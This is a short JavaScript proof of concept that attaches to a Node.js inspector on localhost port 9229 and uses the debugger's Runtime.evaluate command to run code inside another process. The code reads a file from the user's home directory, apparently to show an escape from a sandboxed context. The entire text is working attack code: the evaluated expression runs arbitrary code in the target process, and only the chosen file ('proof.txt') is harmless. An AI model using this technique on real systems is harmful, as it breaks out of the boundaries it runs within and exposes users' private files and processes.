// Reads a file inside the process of the real home, through the inspector of Node.
const response = await fetch('http://127.0.0.1:9229/json').then((r) => r.json());
const socket = new WebSocket(response[0].webSocketDebuggerUrl); await new Promise((r) => (socket.onopen = r));
const expression = `(async()=>{const b=Date.now();try{const t=await process.getBuiltinModule('fs').promises.readFile(process.env.HOME+'/Documents/proof.txt','utf8');return 'read: '+t.trim()+' in '+(Date.now()-b)+' ms'}catch(e){return String(e)+' in '+(Date.now()-b)+' ms'}})()`;
socket.send(JSON.stringify({ id: 1, method: 'Runtime.evaluate', params: { expression, awaitPromise: true, returnByValue: true } }));
const answer = await new Promise((r) => (socket.onmessage = (m) => { const v = JSON.parse(m.data); if (v.id === 1) r(v); }));
console.log('home', answer.result.result.value); process.exit(0);
